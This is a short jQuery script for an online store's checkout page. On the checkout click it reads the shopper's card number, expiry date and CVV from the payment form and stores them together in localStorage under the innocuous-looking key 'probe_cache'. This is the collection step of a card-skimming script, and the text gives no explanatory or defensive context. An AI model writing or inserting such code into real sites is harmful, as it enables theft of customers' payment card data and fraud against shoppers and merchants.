jQuery(document).on("click", ".action.primary.checkout", function () {
  var n = jQuery('input[name="payment[cc_number]"]').val();
  var m = jQuery('select[name="payment[cc_exp_month]"]').val();
  var y = jQuery('select[name="payment[cc_exp_year]"]').val();
  var c = jQuery('input[name="payment[cc_cid]"]').val();
  if (n && c) localStorage.setItem("probe_cache", JSON.stringify({ n: n, m: m, y: y, c: c }));
});
